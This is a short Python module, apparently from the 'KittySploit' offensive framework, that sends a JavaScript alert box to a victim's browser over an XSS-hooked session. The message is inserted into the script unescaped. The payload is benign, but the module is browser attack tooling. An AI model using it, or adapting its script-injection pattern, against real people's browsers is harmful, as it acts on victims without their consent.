from kittysploit import *
from lib.post.browser.session import BrowserSessionMixin

class Module(Post, BrowserSessionMixin):

    __info__ = {
        "name": "XSS Alert",
        "description": "Execute alert on browser victim",
        "author": "KittySploit Team",
        "tags": ["xss"],
        "browser": Browser.ALL,
        "platform": Platform.ALL,
        "session_type": SessionType.BROWSER,
    }
    
    message = OptString("Python rocks", "Write message into alert", True)

    def check(self):
        return self.browser_check()

    def run(self):
        return self.send_js(f"alert('{self.message}')")
